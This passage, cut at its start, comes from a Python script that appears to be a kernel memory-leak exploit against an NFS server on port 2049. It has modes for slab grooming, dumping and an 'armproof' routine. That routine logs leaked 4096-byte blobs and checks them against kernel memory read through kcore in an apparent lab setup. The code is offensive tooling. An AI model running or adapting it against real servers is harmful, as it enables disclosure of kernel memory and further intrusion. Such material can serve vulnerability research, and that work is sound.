        L("[arm]   armed=True status=%s seqid=%#x body=%s"
          % (st, q, len(lb) if lb else 0))
        if not lb or len(lb) < 4096:
            continue
        blob = lb[-4096:]
        kcblob = lab.kc.read(t["addr"] + 0x47, 4096)
        ev = leak_eval(blob, s, c["A"])
        L("[arm]   LEAK: vis=%d n_gi=%d run=%d@%d votes=%d agree2=%s "
          "| kcore predicted run=%d votes=%d | blob==kcore %s"
          % (ev["vis"], ev["n_gi"], ev["run"], ev["run_at"], ev["n_votes"],
             ev["agree2"], c["run"], c["n_votes"],
             blob == kcblob))
        done += 1
        if done >= int(a.rep):
            break
    L("[arm] %d arm proof(s) done" % done)
    return 0


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("mode", nargs="?", default="q1",
                    choices=("segs", "q1", "dump", "slab", "geom", "warm", "armproof"))
    ap.add_argument("--host", default="10.0.3.50")
    ap.add_argument("--port", type=int, default=2049)
    ap.add_argument("--json", default="/tmp/pd_nova.json")
    ap.add_argument("--n", type=int, default=40)
    ap.add_argument("--pre", default="48")
    ap.add_argument("--nexh", default="0")
    ap.add_argument("--nslots", type=int, default=42)
    ap.add_argument("--arm", type=int, default=0)
    ap.add_argument("--leak", type=int, default=0)
    ap.add_argument("--recycle", type=int, default=1)
    ap.add_argument("--rep", type=int, default=2)
    a = ap.parse_args()
    return dict(segs=mode_segs, q1=mode_q1, dump=mode_dump,
                slab=mode_slab, geom=mode_geom,
                warm=mode_warm, armproof=mode_armproof)[a.mode](a)


if __name__ == "__main__":
    sys.exit(main())
